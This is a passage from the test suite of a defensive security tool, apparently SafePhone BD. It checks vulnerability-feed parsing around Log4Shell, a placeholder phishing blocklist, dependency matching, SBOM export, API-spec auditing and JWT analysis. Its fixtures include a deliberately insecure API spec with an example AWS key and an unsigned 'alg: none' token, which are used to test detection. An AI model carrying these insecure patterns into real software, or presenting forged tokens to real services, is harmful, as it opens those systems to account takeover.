  severity: [{ type: "CVSS_V3", score: "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H" }],
  affected: [{
    package: { ecosystem: "Maven", name: "org.apache.logging.log4j:log4j-core" },
    ranges: [{ type: "ECOSYSTEM", events: [{ introduced: "2.0-beta9" }, { fixed: "2.15.0" }] }],
  }],
  published: "2021-12-10T10:15:09Z",
  modified: "2023-11-08T04:11:36Z",
  references: [{ type: "ADVISORY", url: "https://github.com/advisories/GHSA-jfh8-c2jp-5v3q" }],
  database_specific: { cwe_ids: ["CWE-502", "CWE-917"] },
});
const osvParsed = parseDataset(osvLog4j, "OSV fixture");
check("intel: OSV format detected + parsed",
  osvParsed.format === "osv" && osvParsed.records.length === 1
  && osvParsed.rejected === 0);
const osvRec = osvParsed.records[0];
check("intel: OSV record metadata (CVSS from vector, CWE, alias)",
  osvRec.cvssScore === 10 && osvRec.severity === "CRITICAL"
  && osvRec.aliases.includes("CVE-2021-44228")
  && osvRec.cwes.includes("CWE-502")
  && osvRec.affected[0].ranges[0].fixed === "2.15.0");
check("intel: dataset sha256 recorded",
  osvParsed.sha256 === sha256Hex(osvLog4j));

// NVD importer (Log4Shell, accurate CVSS/CWE)
const nvdFixture = JSON.stringify({
  timestamp: "2024-01-15T00:00:00.000",
  vulnerabilities: [{
    cve: {
      id: "CVE-2021-44228", published: "2021-12-10T10:15:09.143",
      lastModified: "2023-11-07T03:11:35.713", vulnStatus: "Analyzed",
      descriptions: [{ lang: "en", value: "Apache Log4j2 JNDI features do not protect against attacker controlled LDAP." }],
      metrics: { cvssMetricV31: [{ type: "Primary", cvssData: {
        baseScore: 10.0, baseSeverity: "CRITICAL",
        vectorString: "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H" } }] },
      weaknesses: [{ description: [{ lang: "en", value: "CWE-502" }] }],
      configurations: [{ nodes: [{ cpeMatch: [{
        vulnerable: true,
        criteria: "cpe:2.3:a:apache:log4j:*:*:*:*:*:*:*:*",
        versionStartIncluding: "2.0-beta9", versionEndExcluding: "2.15.0",
      }] }] }],
      references: [{ url: "https://logging.apache.org/log4j/2.x/security.html" }],
    },
  }, { cve: { id: "NOT-A-CVE" } }, { nope: true }],
});
const nvdParsed = parseDataset(nvdFixture, "NVD fixture");
check("intel: NVD parsed, invalid records rejected with count",
  nvdParsed.format === "nvd" && nvdParsed.records.length === 1
  && nvdParsed.rejected === 2 && nvdParsed.rejectionSamples.length > 0);
check("intel: NVD metadata (CVSS, CWE, CPE range, version)",
  nvdParsed.records[0].cvssScore === 10
  && nvdParsed.records[0].cwes.includes("CWE-502")
  && nvdParsed.records[0].affected[0].name === "apache:log4j"
  && nvdParsed.records[0].affected[0].ranges[0].fixed === "2.15.0"
  && nvdParsed.datasetVersion === "2024-01-15T00:00:00.000");

// CISA KEV importer (Log4Shell entry, accurate dates)
const kevFixture = JSON.stringify({
  title: "CISA Catalog of Known Exploited Vulnerabilities",
  catalogVersion: "2024.01.15", dateReleased: "2024-01-15T00:00:00.000Z",
  count: 1,
  vulnerabilities: [{
    cveID: "CVE-2021-44228", vendorProject: "Apache",
    product: "Log4j2", vulnerabilityName: "Apache Log4j2 Remote Code Execution Vulnerability",
    dateAdded: "2021-12-10", shortDescription: "Apache Log4j2 contains a vulnerability.",
    requiredAction: "Apply updates per vendor instructions.",
    dueDate: "2021-12-24", knownRansomwareCampaignUse: "Known",
    cwes: ["CWE-502"],
  }, { cveID: "bogus" }],
});
const kevParsed = parseDataset(kevFixture, "CISA KEV fixture");
check("intel: KEV parsed, invalid rejected, version tracked",
  kevParsed.format === "kev" && kevParsed.records.length === 1
  && kevParsed.rejected === 1 && kevParsed.datasetVersion === "2024.01.15"
  && kevParsed.records[0].knownExploited?.dateAdded.startsWith("2021-12-10"));

// SafePhone threat-data importer (example-labelled fixture)
const threatFixture = JSON.stringify({
  schemaVersion: 1, dataVersion: 2026122201,
  source: "EXAMPLE ONLY", updatedAt: "2026-12-22",
  blockedDomains: ["phishing.example", "scam.example", "not a domain", "phishing.example"],
  blockedHashes: ["e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855", "zz"],
});
const threatParsed = parseDataset(threatFixture, "threat fixture");
check("intel: threat data indicators + invalid/duplicate counted",
  threatParsed.format === "safephone-threat"
  && threatParsed.indicators.length === 3
  && threatParsed.rejected === 2 && threatParsed.duplicates === 1);

// Unknown / malformed datasets
check("intel: unknown format rejected, not guessed",
  parseDataset(JSON.stringify({ hello: "world" })).format === "unknown"
  && detectDatasetFormat(42) === "unknown");
throws("intel: invalid JSON throws", () => parseDataset("{not json"));
throws("intel: oversized dataset throws",
  () => parseDataset(" ".repeat(33 * 1024 * 1024)));

// Store: merge, KEV enrichment, incremental update, lookup/search
const store = new IntelStore();
check("intel: shipped store starts empty (no invented data)",
  store.stats().recordCount === 0 && store.stats().datasets.length === 0
  && store.lookup("CVE-2021-44228") === null);
const api = createIntelApi(store);
const imp1 = api.importDataset(osvLog4j, "OSV fixture");
check("intel: import adds record + dataset meta",
  imp1.merge.added === 1 && imp1.meta.format === "osv"
  && store.lookup("CVE-2021-44228")?.id === "GHSA-jfh8-c2jp-5v3q"
  && store.lookup("GHSA-jfh8-c2jp-5v3q")?.cvssScore === 10);
const imp2 = api.importDataset(kevFixture, "CISA KEV fixture");
check("intel: KEV enriches existing record, no duplicate",
  imp2.merge.kevEnriched === 1 && store.stats().recordCount === 1
  && store.stats().kevCount === 1
  && store.lookup("CVE-2021-44228")?.knownExploited !== undefined
  && store.lookup("CVE-2021-44228")?.cvssScore === 10);
const imp3 = api.importDataset(osvLog4j, "OSV fixture again");
check("intel: re-import same version is unchanged (incremental)",
  imp3.merge.added === 0 && imp3.merge.unchanged === 1
  && store.stats().datasets.length === 3);
const osvUpdated = JSON.stringify({
  id: "GHSA-jfh8-c2jp-5v3q", aliases: ["CVE-2021-44228"],
  summary: "Remote code injection in Log4j (updated)",
  severity: [{ type: "CVSS_V3", score: "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H" }],
  affected: [{
    package: { ecosystem: "Maven", name: "org.apache.logging.log4j:log4j-core" },
    ranges: [{ type: "ECOSYSTEM", events: [{ introduced: "2.0-beta9" }, { fixed: "2.17.0" }] }],
  }],
  published: "2021-12-10T10:15:09Z", modified: "2024-06-01T00:00:00Z",
});
const imp4 = api.importDataset(osvUpdated, "OSV fixture v2");
check("intel: newer modifiedAt replaces, KEV evidence kept",
  imp4.merge.updated === 1
  && store.lookup("CVE-2021-44228")?.affected[0].ranges[0].fixed === "2.17.0"
  && store.lookup("CVE-2021-44228")?.knownExploited !== undefined);
check("intel: search by package/title",
  api.searchVulns("log4j").length === 1 && api.searchVulns("nope-xyz").length === 0);
check("intel: stale detection (old source date)",
  store.stats(new Date("2027-01-01T00:00:00Z")).stale === true);

// Correlation: dependency matching incl. false positives
const gradleVuln = "dependencies {\n  implementation 'org.apache.logging.log4j:log4j-core:2.14.1'\n}";
const gradleFixed = "dependencies {\n  implementation 'org.apache.logging.log4j:log4j-core:2.17.0'\n}";
const gradleRange = "dependencies {\n  implementation 'org.apache.logging.log4j:log4j-core:2.14.1'\n  implementation 'com.example:other-lib:1.0.0'\n}";
const corrHit = correlateManifests([{ name: "build.gradle", text: gradleVuln }], store);
check("intel: vulnerable dependency matched with evidence",
  corrHit.findings.length === 1
  && corrHit.findings[0].findingId === "INT-001"
  && corrHit.findings[0].severity === "CRITICAL"
  && corrHit.findings[0].evidence.includes("CVE-2021-44228")
  && corrHit.findings[0].intel?.knownExploited === true
  && corrHit.findings[0].intel?.cvssScore === 10);
const corrFixed = correlateManifests([{ name: "build.gradle", text: gradleFixed }], store);
check("intel: fixed version produces NO finding (false-positive guard)",
  corrFixed.findings.length === 0);
const corrOther = correlateManifests([{ name: "build.gradle", text: gradleRange }], store);
check("intel: unrelated package not matched",
  corrOther.findings.length === 1
  && !corrOther.findings[0].evidence.includes("other-lib"));
check("intel: matchDependencies unpinned never matches",
  matchDependencies([{ name: "org.apache.logging.log4j:log4j-core",
    version: "^2.14.1", ecosystem: "Maven" }], store).length === 0);
check("intel: empty store correlates to nothing",
  correlateManifests([{ name: "build.gradle", text: gradleVuln }],
    new IntelStore()).findings.length === 0);

// Indicator correlation: domain (incl subdomain) + hash
api.importDataset(threatFixture, "threat fixture");
const domHit = correlateDomain("login.phishing.example", store);
check("intel: subdomain of blocked domain matched",
  domHit.findings.length === 1 && domHit.findings[0].findingId === "INT-003");
check("intel: clean domain not matched",
  correlateDomain("example.com", store).findings.length === 0
  && correlateDomain("notphishing.example", store).findings.length === 0);
const hashHit = correlateHash(
  "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855", store);
check("intel: hash indicator matched",
  hashHit.findings.length === 1 && hashHit.findings[0].findingId === "INT-004");
check("intel: unknown hash not matched",
  correlateHash("a".repeat(64), store).findings.length === 0);

// Risk queue integration: KEV/CVSS intel points, band never crosses
const kevFinding = corrHit.findings[0];
const plainCritical = mkFinding({ findingId: "PWD-001", category: "password",
  severity: "CRITICAL", confidence: 100, evidence: "weak" });
const qIntel = buildRiskQueue([mkResult([plainCritical]), corrHit]);
check("intel: KEV finding scores with intel bonus and ranks first",
  qIntel.items[0].finding.findingId === "INT-001"
  && qIntel.items[0].priority.factors.intelPoints === 5
  && qIntel.items[0].priority.score <= 99
  && qIntel.items[0].priority.why.en.includes("known-exploited"));
check("intel: intel bonus cannot cross severity band",
  priorityScore(mkFinding({ severity: "HIGH", confidence: 100, category: "cors",
    intel: { knownExploited: true, cvssScore: 10 } }), 5)
  < priorityScore(mkFinding({ severity: "CRITICAL", confidence: 0,
    category: "misc", reference: { kind: "device", value: "x" } })));
check("intel: no intel = no bonus (nothing invented)",
  priorityScore(mkFinding({ severity: "HIGH", confidence: 100, category: "cors" }))
  === 60 + 9 + 5);
check("intel: validateFinding sanitizes intel annotation",
  validateFinding({ ...mkFinding({}), intel: { cveId: "cve-2021-44228",
    cvssScore: 99, knownExploited: "yes" } })?.intel?.cveId === "CVE-2021-44228"
  && validateFinding({ ...mkFinding({}), intel: { cvssScore: 99 } })
    ?.intel?.cvssScore === undefined);

// Serialization round-trip (offline persistence)
const restored = IntelStore.deserialize(store.serialize());
check("intel: serialize/deserialize round-trip",
  restored !== null && restored.stats().recordCount === store.stats().recordCount
  && restored.lookup("CVE-2021-44228")?.knownExploited !== undefined
  && restored.lookupDomain("phishing.example") !== null);
check("intel: corrupt serialization rejected",
  IntelStore.deserialize("{broken") === null);

// Large synthetic dataset performance (TEST ids, not real data)
const bulk = [];
for (let i = 0; i < 20000; i++) {
  bulk.push({
    id: `TEST-${String(i).padStart(6, "0")}`,
    summary: `Synthetic test record ${i}`,
    affected: [{ package: { ecosystem: "npm", name: `test-pkg-${i}` },
      ranges: [{ type: "SEMVER", events: [{ introduced: "0" }, { fixed: "2.0.0" }] }] }],
    published: "2024-01-01T00:00:00Z", modified: "2024-01-02T00:00:00Z",
  });
}
const bulkText = JSON.stringify({ vulns: bulk });
const bulkStore = new IntelStore();
const t0 = Date.now();
const bulkParsed = parseDataset(bulkText, "synthetic bulk fixture");
const tParse = Date.now() - t0;
const t1 = Date.now();
bulkStore.merge(bulkParsed, "synthetic bulk fixture");
const tMerge = Date.now() - t1;
const t2 = Date.now();
const bulkMatch = matchDependencies(
  [{ name: "test-pkg-19999", version: "1.0.0", ecosystem: "npm" },
   { name: "test-pkg-19999", version: "2.0.0", ecosystem: "npm" }],
  bulkStore);
const tMatch = Date.now() - t2;
console.log(`intel perf: 20000 records, ${(bulkText.length / 1048576).toFixed(1)} MiB JSON, ` +
  `parse ${tParse} ms, merge ${tMerge} ms, match ${tMatch} ms`);
check("intel: bulk 20k records parsed/merged/matched correctly",
  bulkParsed.records.length === 20000 && bulkStore.stats().recordCount === 20000
  && bulkMatch.length === 1 && bulkMatch[0].record.id === "TEST-019999");
check("intel: bulk parse+merge within generous bound (<15s)",
  tParse + tMerge < 15000);


/* SBOM export (CycloneDX 1.5 + SPDX 2.3) */
const sbomOpts = {
  timestamp: "2026-12-23T00:00:00.000Z",
  uuid: "123e4567-e89b-42d3-a456-426614174000",
};
const sbomFiles = [
  { name: "package.json", text: JSON.stringify({ dependencies: {
    "@angular/animation": "12.3.1", lodash: "^4.17.21", express: "4.18.2" } }) },
  { name: "requirements.txt", text: "Django==4.2.1\nrequests>=2.0\n" },
  { name: "Pipfile", text: "flask==3.0.0\n" },
  { name: "composer.json", text: JSON.stringify({ require: {
    "monolog/monolog": "3.4.0", php: ">=8.1" } }) },
  { name: "go.mod", text: "module example.com/app\n\nrequire github.com/gorilla/mux v1.8.0\n" },
  { name: "Cargo.toml", text: "[dependencies]\nserde = \"1.0.197\"\n" },
  { name: "pubspec.yaml", text: "dependencies:\n  http: ^0.13.6\n" },
  { name: "Gemfile", text: "gem 'rails', '7.1.2'\ngem 'puma'\n" },
  { name: "pom.xml", text: "<project><dependencies><dependency>" +
    "<artifactId>log4j-core</artifactId></dependency></dependencies></project>" },
  { name: "build.gradle", text:
    "implementation 'org.apache.logging.log4j:log4j-core:2.14.1'" },
  { name: "App.csproj", text:
    '<Project><ItemGroup><PackageReference Include="Newtonsoft.Json" Version="13.0.3" /></ItemGroup></Project>' },
  { name: "Package.swift", text:
    '.package(url: "https://github.com/apple/swift-argument-parser", from: "1.2.3")' },
];
const sbom = generateSbom(sbomFiles, null, sbomOpts);
const comp = (name) => sbom.components.find((c) => c.sourceName === name);
check("sbom: all 11 manifest types parsed into components",
  sbom.components.length === 17 && sbom.manifests.length === 12);
check("sbom: CycloneDX structural validation clean",
  validateCycloneDx(sbom.cyclonedx).length === 0
  && sbom.cyclonedx.bomFormat === "CycloneDX"
  && sbom.cyclonedx.specVersion === "1.5"
  && sbom.cyclonedx.serialNumber === `urn:uuid:${sbomOpts.uuid}`
  && sbom.cyclonedx.metadata.tools[0].name === "SafePhone BD"
  && sbom.cyclonedx.metadata.tools[0].version === "2.0.0");
check("sbom: SPDX structural validation clean",
  validateSpdx(sbom.spdx).length === 0
  && sbom.spdx.spdxVersion === "SPDX-2.3"
  && sbom.spdx.dataLicense === "CC0-1.0"
  && sbom.spdx.SPDXID === "SPDXRef-DOCUMENT"
  && sbom.spdx.documentNamespace.endsWith(sbomOpts.uuid)
  && sbom.spdx.creationInfo.creators[0] === "Tool: SafePhone BD-2.0.0");
check("sbom: JSON round-trip parse both formats",
  JSON.parse(JSON.stringify(sbom.cyclonedx)).components.length === 17
  && JSON.parse(JSON.stringify(sbom.spdx)).packages.length === 17);
check("sbom: npm scoped purl + group",
  comp("@angular/animation").purl === "pkg:npm/%40angular/animation@12.3.1"
  && comp("@angular/animation").group === "@angular");
check("sbom: unpinned spec asserts no exact version",
  comp("lodash").pinnedVersion === null
  && comp("lodash").purl === "pkg:npm/lodash"
  && !("version" in sbom.cyclonedx.components.find((c) => c.name === "lodash"))
  && sbom.cyclonedx.components.find((c) => c.name === "lodash")
    .properties.some((p) => p.name === "safephone:version-spec"
      && p.value === "^4.17.21")
  && !("versionInfo" in sbom.spdx.packages.find((p) => p.name === "lodash")));
check("sbom: PyPI name normalized in purl, pinned version kept",
  comp("Django").purl === "pkg:pypi/django@4.2.1"
  && comp("flask").purl === "pkg:pypi/flask@3.0.0");
check("sbom: Maven gradle group/artifact purl",
  comp("org.apache.logging.log4j:log4j-core").purl
    === "pkg:maven/org.apache.logging.log4j/log4j-core@2.14.1");
check("sbom: pom.xml artifact without group gets no purl/version",
  comp("log4j-core").purl === null && comp("log4j-core").pinnedVersion === null);
check("sbom: composer purl; platform php gets none",
  comp("monolog/monolog").purl === "pkg:composer/monolog/monolog@3.4.0"
  && comp("php").purl === null);
check("sbom: go/cargo/pub/gem/nuget/swift purls",
  comp("github.com/gorilla/mux").purl === "pkg:golang/github.com/gorilla/mux@v1.8.0"
  && comp("serde").purl === "pkg:cargo/serde@1.0.197"
  && comp("http").purl === "pkg:pub/http@0.13.6"
  && comp("rails").purl === "pkg:gem/rails@7.1.2"
  && comp("Newtonsoft.Json").purl === "pkg:nuget/Newtonsoft.Json@13.0.3"
  && comp("https://github.com/apple/swift-argument-parser").purl
    === "pkg:swift/github.com/apple/swift-argument-parser@1.2.3");
check("sbom: gem without version stays versionless",
  comp("puma").pinnedVersion === null && comp("puma").purl === "pkg:gem/puma");
check("sbom: no invented license/hash/supplier in CycloneDX",
  sbom.cyclonedx.components.every((c) =>
    !("licenses" in c) && !("hashes" in c) && !("supplier" in c)
    && !("scope" in c)));
check("sbom: SPDX unknowns are NOASSERTION, filesAnalyzed false",
  sbom.spdx.packages.every((p) =>
    p.downloadLocation === "NOASSERTION" && p.filesAnalyzed === false
    && p.supplier === "NOASSERTION" && p.licenseConcluded === "NOASSERTION"
    && p.licenseDeclared === "NOASSERTION"
    && p.copyrightText === "NOASSERTION"));
check("sbom: bom-refs and SPDXIDs unique",
  new Set(sbom.cyclonedx.components.map((c) => c["bom-ref"])).size === 17
  && new Set(sbom.spdx.packages.map((p) => p.SPDXID)).size === 17);
check("sbom: no intel store = no vulnerability section/annotations",
  !("vulnerabilities" in sbom.cyclonedx)
  && sbom.spdx.packages.every((p) => !("annotations" in p))
  && sbom.matches.length === 0);

const dedup = collectSbomComponents([
  { name: "a/package.json", text: '{"dependencies":{"lodash":"4.17.21"}}' },
  { name: "b/package.json", text: '{"dependencies":{"lodash":"4.17.21","express":"4.18.2"}}' },
  { name: "c/package.json", text: '{"dependencies":{"lodash":"4.17.20"}}' },
]);
check("sbom: duplicates deduped, different versions kept",
  dedup.components.length === 3
  && dedup.components.find((c) => c.pinnedVersion === "4.17.21")
    .manifests.length === 2);
const emptySbom = generateSbom(
  [{ name: "package.json", text: '{"dependencies":{}}' }], null, sbomOpts);
check("sbom: empty scan = valid empty SBOM, no vuln section",
  emptySbom.components.length === 0
  && validateCycloneDx(emptySbom.cyclonedx).length === 0
  && validateSpdx(emptySbom.spdx).length === 0
  && !("vulnerabilities" in emptySbom.cyclonedx));
throws("sbom: no manifest rejected",
  () => generateSbom([{ name: "main.py", text: "print(1)" }]));

const sbomStore = new IntelStore();
sbomStore.merge(parseDataset(osvLog4j, "OSV fixture"), "OSV fixture");
sbomStore.merge(parseDataset(kevFixture, "CISA KEV fixture"), "CISA KEV fixture");
const sbomIntel = generateSbom(sbomFiles, sbomStore, sbomOpts);
check("sbom: intel match included with provenance + KEV + CWE",
  sbomIntel.cyclonedx.vulnerabilities.length === 1
  && sbomIntel.cyclonedx.vulnerabilities[0].id === "GHSA-jfh8-c2jp-5v3q"
  && sbomIntel.cyclonedx.vulnerabilities[0].references[0].id === "CVE-2021-44228"
  && sbomIntel.cyclonedx.vulnerabilities[0].ratings[0].score === 10
  && sbomIntel.cyclonedx.vulnerabilities[0].cwes.includes(502)
  && sbomIntel.cyclonedx.vulnerabilities[0].affects[0].ref
    === "pkg:maven/org.apache.logging.log4j/log4j-core@2.14.1"
  && sbomIntel.cyclonedx.vulnerabilities[0].properties
    .some((p) => p.name === "safephone:dataset" && p.value.includes("OSV fixture"))
  && sbomIntel.cyclonedx.vulnerabilities[0].properties
    .some((p) => p.name === "safephone:known-exploited"
      && p.value.includes("2021-12-10"))
  && validateCycloneDx(sbomIntel.cyclonedx).length === 0);
check("sbom: SPDX annotation only on matched package",
  sbomIntel.spdx.packages.filter((p) => p.annotations).length === 1
  && sbomIntel.spdx.packages.find((p) => p.annotations)
    .annotations[0].comment.includes("CVE-2021-44228")
  && validateSpdx(sbomIntel.spdx).length === 0);
const sbomFixed = generateSbom(
  [{ name: "build.gradle", text:
    "implementation 'org.apache.logging.log4j:log4j-core:2.17.0'" }],
  sbomStore, sbomOpts);
check("sbom: fixed version excluded from vulnerabilities",
  sbomFixed.matches.length === 0
  && !("vulnerabilities" in sbomFixed.cyclonedx)
  && sbomFixed.spdx.packages.every((p) => !("annotations" in p)));
const lodashStore = new IntelStore();
lodashStore.merge(parseDataset(JSON.stringify({
  id: "TEST-LODASH-1",
  affected: [{ package: { ecosystem: "npm", name: "lodash" },
    ranges: [{ type: "SEMVER", events: [{ introduced: "0" }, { fixed: "4.17.21" }] }] }],
}), "synthetic fixture"), "synthetic fixture");
check("sbom: unpinned spec never matched as vulnerable",
  generateSbom([{ name: "package.json",
    text: '{"dependencies":{"lodash":"^4.17.20"}}' }],
    lodashStore, sbomOpts).matches.length === 0
  && generateSbom([{ name: "package.json",
    text: '{"dependencies":{"lodash":"4.17.20"}}' }],
    lodashStore, sbomOpts).matches.length === 1);

const weird = generateSbom([{ name: "package.json", text: JSON.stringify({
  dependencies: { 'we"ird\\pkg<tag>': "1.0.0", "বাংলা-pkg": "2.0.0" } }) }],
  null, sbomOpts);
const weirdRoundTrip = JSON.parse(JSON.stringify(weird.cyclonedx));
check("sbom: special characters escaped, round-trip intact",
  weirdRoundTrip.components.some((c) => c.name === 'we"ird\\pkg<tag>')
  && weirdRoundTrip.components.every((c) =>
    !c.purl || (!c.purl.includes('"') && !c.purl.includes(" ")
      && !c.purl.includes("<")))
  && validateCycloneDx(weird.cyclonedx).length === 0
  && validateSpdx(weird.spdx).length === 0);
const sbomAgain = generateSbom(sbomFiles, null, sbomOpts);
const sbomLater = generateSbom(sbomFiles, null,
  { ...sbomOpts, timestamp: "2026-12-24T00:00:00.000Z" });
check("sbom: deterministic except timestamp/serial",
  JSON.stringify(sbom.cyclonedx) === JSON.stringify(sbomAgain.cyclonedx)
  && JSON.stringify(sbom.spdx) === JSON.stringify(sbomAgain.spdx)
  && JSON.stringify(sbom.cyclonedx.components)
    === JSON.stringify(sbomLater.cyclonedx.components)
  && JSON.stringify(sbom.spdx.packages)
    === JSON.stringify(sbomLater.spdx.packages));
check("sbom: components deterministically ordered",
  JSON.stringify(sbom.components.map((c) => c.ecosystem))
    === JSON.stringify([...sbom.components]
      .sort((a, b) => a.ecosystem.localeCompare(b.ecosystem))
      .map((c) => c.ecosystem)));
check("sbom: validators reject broken documents",
  validateCycloneDx({ bomFormat: "Nope" }).length > 0
  && validateCycloneDx({ ...sbom.cyclonedx, vulnerabilities: [] }).length > 0
  && validateSpdx({ spdxVersion: "SPDX-2.3" }).length > 0
  && buildPurl("Maven", "artifact-only", "1.0.0") === null
  && buildPurl("generic", "whatever", "1.0.0") === null);


/* Phase 17 — API security */
import {
  analyzeApiSpec, analyzeGraphql, analyzeJwt, apiReportMarkdown,
  buildRequests, diffSpecs, evaluateTarget, exportPostmanCollection,
  hostBlockReason, inspectResponse, parseApiSpec, parseYamlSubset,
  resetActiveRequestCount, runActiveTest, validateAgainstSchema,
  verifyJwtHs256,
} from "./dist/api.js";

const weakSpec = JSON.stringify({
  openapi: "3.0.3",
  info: { title: "Weak API", version: "1.0" },
  servers: [{ url: "http://api.weak.example.com" }],
  paths: {
    "/admin/reset": { post: { responses: { "200": { description: "ok" } } } },
    "/users/{userId}": { get: {
      parameters: [{ name: "userId", in: "path", required: true, schema: { type: "string" } }],
      responses: { "200": { description: "ok", content: { "application/json": {
        schema: { type: "object", properties: {
          name: { type: "string" }, password: { type: "string" },
          stack: { type: "string" } } } } } } },
    } },
    "/login": { post: {
      parameters: [{ name: "password", in: "query", schema: { type: "string" } }],
      responses: { "200": { description: "ok" } },
    } },
    "/legacy": { trace: { summary: "old", deprecated: true,
      responses: { "200": { description: "ok" } } } },
    "/items/list": { get: { responses: { "200": { description: "ok",
      content: { "application/json": { schema: { type: "array",
        items: { type: "object", properties: { id: { type: "integer" } } } } } } } } } },
  },
  components: { securitySchemes: {
    keyInQuery: { type: "apiKey", in: "query", name: "api_key" },
    oldOauth: { type: "oauth2", flows: {
      implicit: { authorizationUrl: "http://auth.example.com/authorize", scopes: {} },
      password: { tokenUrl: "https://auth.example.com/token", scopes: {} },
    } },
    basic: { type: "http", scheme: "basic" },
    cookieAuth: { type: "apiKey", in: "cookie", name: "session" },
  } },
  "x-example-key": "AKIAIOSFODNN7EXAMPLE",
});
const weakInv = parseApiSpec(weakSpec);
check("api: inventory counts endpoints/methods",
  weakInv.endpoints.length === 5 && weakInv.methodCounts.POST === 2
  && weakInv.docCoverage.percent === 20);
const weakApi = analyzeApiSpec(weakInv);
const weakIds = ids(weakApi);
check("api: unauthenticated mutating + admin flagged",
  weakIds.includes("API-001") && weakIds.includes("API-024"));
check("api: BOLA indicator is POTENTIAL with CWE",
  weakApi.findings.some((f) => f.findingId === "API-003"
    && f.verification === "POTENTIAL" && f.cwe === "CWE-639"));
check("api: excessive exposure + http server + secret in spec",
  ["API-004", "API-007", "API-009"].every((id) => weakIds.includes(id)));
check("api: secret value redacted from findings",
  !JSON.stringify(weakApi).includes("AKIAIOSFODNN7EXAMPLE"));
check("api: query secret, apiKey-in-query, basic, cookie, oauth flows",
  ["API-021", "API-008", "API-014", "API-020", "API-015", "API-018", "API-016"]
    .every((id) => weakIds.includes(id)));
check("api: trace, deprecated, pagination, rate-limit, doc coverage",
  ["API-006", "API-023", "API-022", "API-005", "API-026"]
    .every((id) => weakIds.includes(id)));
check("api: unbounded string/array input flagged",
  weakIds.includes("API-010") && weakIds.includes("API-011"));
check("api: findings carry verification + CWE",
  weakApi.findings.every((f) => f.verification && /^CWE-\d+$/.test(f.cwe ?? "")));
check("api: findings feed risk queue (api exposure)",
  buildRiskQueue([weakApi]).items.length > 0);

const cleanSpec = JSON.stringify({
  openapi: "3.1.0",
  info: { title: "Clean API", version: "2.0" },
  servers: [{ url: "https://api.clean.example.com" }],
  security: [{ oauth: [] }],
  paths: {
    "/things/{thingId}": { get: {
      summary: "Get one thing", tags: ["things"],
      parameters: [{ name: "thingId", in: "path", required: true,
        schema: { type: "string", format: "uuid", maxLength: 36 } }],
      responses: {
        "200": { description: "ok", content: { "application/json": {
          schema: { type: "object", additionalProperties: false, properties: {
            id: { type: "string", format: "uuid", maxLength: 36 },
            title: { type: "string", maxLength: 200 },
            labels: { type: "array", maxItems: 20,
              items: { type: "string", maxLength: 50 } } } } } } },
        "403": { description: "forbidden" },
        "404": { description: "not found" },
        "429": { description: "rate limited" },
      },
    } },
    "/things": { post: {
      summary: "Create thing", tags: ["things"],
      requestBody: { content: { "application/json": { schema: {
        type: "object", properties: {
          title: { type: "string", maxLength: 200 } } } } } },
      responses: { "201": { description: "created" },
        "400": { description: "bad" }, "429": { description: "slow down" } },
    } },
  },
  components: { securitySchemes: {
    oauth: { type: "oauth2", description: "Authorization Code with PKCE (code_challenge S256) required",
      flows: { authorizationCode: {
        authorizationUrl: "https://auth.example.com/authorize",
        tokenUrl: "https://auth.example.com/token", scopes: {} } } },
  } },
});
const cleanApi = analyzeApiSpec(parseApiSpec(cleanSpec));
check("api: clean spec has zero findings (false-positive guard)",
  cleanApi.findings.length === 0);

const yamlSpec = [
  "openapi: 3.0.0",
  "info:",
  "  title: YAML API",
  "  version: '1.0'",
  "servers:",
  "  - url: https://api.yaml.example.com",
  "paths:",
  "  /ping:",
  "    get:",
  "      summary: Ping",
  "      responses:",
  "        '200':",
  "          description: ok",
].join("\n");
const yamlInv = parseApiSpec(yamlSpec);
check("api: YAML spec parsed (inventory + server)",
  yamlInv.title === "YAML API" && yamlInv.endpoints.length === 1
  && yamlInv.servers[0] === "https://api.yaml.example.com");
check("api: YAML alias not expanded, merge key rejected",
  JSON.stringify(parseYamlSubset("a: &x 1\nb: *x")).includes("__alias__"));
throws("api: YAML merge key throws", () => parseYamlSubset("a:\n  <<: 1"));
throws("api: invalid JSON spec throws", () => parseApiSpec("{nope"));
throws("api: non-OpenAPI throws", () => parseApiSpec('{"hello":1}'));
throws("api: oversized spec throws",
  () => parseApiSpec("openapi: 3.0.0\n# " + "x".repeat(2 * 1024 * 1024)));
const swagger2 = parseApiSpec(JSON.stringify({
  swagger: "2.0", info: { title: "Old", version: "1" },
  host: "api.old.example.com", schemes: ["https"], basePath: "/v1",
  paths: { "/a": { get: { summary: "A", responses: { "200": { description: "ok" } } } } },
  securityDefinitions: { k: { type: "apiKey", in: "header", name: "X-Key" } },
}));
check("api: Swagger 2.0 parsed with server + schemes",
  swagger2.specVersion === "2.0" && swagger2.servers[0] === "https://api.old.example.com/v1"
  && "k" in swagger2.schemes);

const diff = diffSpecs(parseApiSpec(cleanSpec), weakInv);
check("api: spec diff added/removed",
  diff.added.length === 5 && diff.removed.length === 2);
const changedSpec = JSON.parse(cleanSpec);
changedSpec.paths["/things"].post.security = [];
const diff2 = diffSpecs(parseApiSpec(cleanSpec), parseApiSpec(JSON.stringify(changedSpec)));
check("api: spec diff detects auth change",
  diff2.changed.some((c) => c.endpoint === "POST /things"
    && c.changes.some((x) => x.startsWith("auth:"))));

/* JWT */
const b64url = (obj) => Buffer.from(JSON.stringify(obj)).toString("base64url");
const nowSec = 1800000000;
const badJwt = `${b64url({ alg: "none" })}.${b64url({ sub: "1", password: "hunter2" })}.`;
const badJwtResult = analyzeJwt(badJwt, nowSec);
check("jwt: alg none + no signature + no exp + sensitive claim",
  ["JWT-001", "JWT-008", "JWT-003", "JWT-007"]
    .every((id) => ids(badJwtResult).includes(id)));
check("jwt: token/claim values never echoed",
  !JSON.stringify(badJwtResult).includes("hunter2")
  && !JSON.stringify(badJwtResult).includes(badJwt));
const goodJwt = `${b64url({ alg: "RS256", typ: "JWT" })}.` +
  `${b64url({ sub: "1", iss: "https://auth.example.com", aud: "api", exp: nowSec + 3600 })}.c2ln`;
check("jwt: clean token has zero findings",
  analyzeJwt(goodJwt, nowSec).findings.length === 0);
const expiredJwt = `${b64url({ alg: "RS256", typ: "JWT" })}.` +
  `${b64url({ iss: "x", aud: "y", exp: nowSec - 10 })}.c2ln`;
